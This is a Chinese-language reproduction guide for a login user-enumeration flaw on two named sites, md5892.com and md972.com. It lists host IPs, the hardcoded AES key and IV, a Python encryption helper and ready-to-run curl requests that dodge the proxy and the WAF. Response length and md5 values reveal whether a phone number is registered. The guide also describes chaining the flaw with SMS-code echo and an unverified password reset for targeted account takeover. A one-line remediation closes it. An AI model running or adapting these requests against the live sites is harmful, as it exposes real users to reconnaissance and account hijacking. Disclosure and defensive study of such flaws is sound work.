# md5892.com / md972.com  /actForPhone/login  登录用户枚举

## 1. 前置条件

- 零凭据、零 token、零 Cookie，不需要先登录。
- `name` 与 `password` 必须是 **AES-128-CBC / PKCS7** 的 base64 密文（前端 H5 包内硬编码）：
  - key = `l0FwmUSU7iDMNhdL` (16B)
  - IV  = `IOWGygDLuKWmEn7U` (16B)
- 必须 `--noproxy '*'` 直连（走代理会拿到拦截页或超时，是最常见假阴性）；UA 用浏览器串（WAF 对 UA 有卡口）；串行 ≥3s。
- 两个等价入口（同一后端、同路径、同行为）：
  - `https://md5892.com:8072/actForPhone/login` ← **首选**，免 `--resolve`
  - `https://md972.com:9928/actForPhone/login`  ← 需 `--resolve md972.com:9928:<宿主IP>` + `Host: md972.com`
  - 已知宿主：`20.189.122.89`、`104.214.177.164`
- 阳性基线不必用他人账号：**自己注册一个号**，它的手机号必然命中断言「密码错误」分支；阴性基线任取一个确定未注册的号（如未投放号段）即可。

## 2. 加密 helper

```python
from base64 import b64encode
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

KEY = b"l0FwmUSU7iDMNhdL"
IV  = b"IOWGygDLuKWmEn7U"

def enc(s: str) -> str:
    return b64encode(AES.new(KEY, AES.MODE_CBC, IV).encrypt(pad(s.encode(), 16))).decode()

if __name__ == "__main__":
    import sys
    print(enc(sys.argv[1]))   # python3 enc.py 19900000001
```

## 3. 请求

```bash
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1'

# A) 阴性基线：不存在的手机号 + 任意口令
N=$(python3 enc.py 19900000001)
P=$(python3 enc.py 'WrongPass!123')
curl -sk -m 20 --noproxy '*' -A "$UA" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -X POST 'https://md5892.com:8072/actForPhone/login' \
  --data "name=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$N")&password=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$P")&version=36&channel=h5&source=web" \
  -w '\n--- %{http_code} %{size_download}B\n' -o /tmp/A.txt
md5sum /tmp/A.txt; cat /tmp/A.txt

# B) 待测：已注册手机号 + 任意错误口令（同样两组密文，只换 name 明文）
curl -sk -m 20 --noproxy '*' -A "$UA" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -X POST 'https://md5892.com:8072/actForPhone/login' \
  --data "name=<AES(待测手机号)>&password=<AES(任意错误口令)>&version=36&channel=h5&source=web" \
  -w '\n--- %{http_code} %{size_download}B\n' -o /tmp/B.txt
md5sum /tmp/B.txt; cat /tmp/B.txt

# C) 双宿主复现（排除单点伪影/拦截层）—— 同两条请求换宿主重放
curl -sk -m 20 --noproxy '*' --resolve md972.com:9928:20.189.122.89 \
  -A "$UA" -H 'Host: md972.com' -H 'Content-Type: application/x-www-form-urlencoded' \
  -X POST 'https://md972.com:9928/actForPhone/login' --data '<同上 A 的 body>' \
  -w '\n--- %{http_code} %{size_download}B\n' -o /tmp/A89.txt
```

> 原始请求体里的 `password` 密文对应的是某真实账号口令，已脱敏；任何错误口令都走同一分支，替换不影响判定。
> 原材料的 `source=web` 字段在传递中出现过文本污染（`soucommand execution validation=web`），按同站其他接口（`/pay/xsYlPay` 用 `version=36&channel=web&source=web`）可确认字段名为 `source`。

## 4. 判据（文案 + 长度 + md5，三量分叉）

| 分支 | 状态 | 长度 | md5 | 响应体 |
|---|---|---|---|---|
| 手机号**不存在** | 200 | **77B** | `8fafcc7cf8fddd135331e69c9b45f929` | `{"status":"_0001","message":"对不起，不存在此用户,请重新登录"}` |
| 手机号**已注册** + 错口令 | 200 | **69B** | `64c62d7a…`（完整值见落盘文件，材料中段被文本污染；以长度+文案为主判据） | `{"status":"_0001","message":"对不起,密码错误,请重新登录"}` |

判读顺序：
1. 先打阴性基线（确定不存在的号），记下 `长度 / md5 / 文案`；
2. 再打待测号 + 任意错误口令；
3. 长度 69B 或文案含「密码错误」→ **该手机号已注册**；77B 或「不存在此用户」→ 未注册；
4. 换第二个宿主（`.89` ↔ `.164`）重放同一对请求，md5 应逐字节一致；不一致说明打到了拦截层或别的 vhost，本次样本作废。

## 5. 旁证：排除「统一拦截页」（四态 md5 互不相同）

```bash
# 零 token
curl -sk --noproxy '*' -A "$UA" -X POST 'https://md5892.com:8072/actForPhone/verifyUsername' \
  --data 'give_type=1&give_nick_name=<手机号>&version=36&channel=h5&source=web'
# → 200 / 56B / md5=545f5d7b… / {"status":"_0001","message":"赠送账户不能为空!"}

# 失效 token
curl -sk --noproxy '*' -A "$UA" -X POST 'https://md5892.com:8072/actForPhone/ajaxUesDetailForPhone' \
  --data 'token=cad81ace122f3e358892c5343bd0a5e8&page=1&action=0&version=36&channel=h5&source=web'
# → 200 / 60B / md5=361b7b482c54b99762cf7e0ac39e54f1 / {"status":"_4001","message":"登录失效,请重新登录!"}
```

四组响应（77B / 69B / 56B / 60B）文案、长度、md5 全不同 → 各为真实业务分支，不是统一错误页。

## 6. 影响与串联

- 无凭据即可判定任意手机号是否为本站注册用户，可用于定向而非盲扫的账号接管前置侦察。
- 与「验证码回显（sendPC）+ 找回口令无身份校验重置」链串联时，先枚举确认目标手机号为真实用户，再走接管原语，可把随机扫号收敛到指定自然人账号。
- 边界（如实标注）：本条目判据是「三量分叉在双宿主逐字节复现」，**未做批量枚举**（零放大），「可用于批量枚举」是由该分叉直接推得的影响判断。

## 7. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 返回 404 / 别的站点页面 | 打的是 `IP:端口` 但没带 `Host:` / 没 `--resolve`，SNI 落到别的 vhost |
| 一串 HTML / 403 / 超时 | 走了代理或 UA 没过 WAF；改 `--noproxy '*'` + 浏览器 UA |
| 两分支文案都一样 / 都在 100B 以上 | `name`/`password` 未加密或加密参数不对（key/IV/PKCS7），被当异常分支 |
| 同一号两次结果不同 | 并发/限速导致落到限流页；串行 ≥3s 重测 |
| 只有一台宿主上有分叉 | 该宿主可能是拦截层或镜像不同步；换 `.89` / `.164` 交叉复现 |

## 8. 修复建议

登录失败统一文案与统一响应长度（不论用户是否存在），并对同一 IP/手机号做失败计数与递增延时。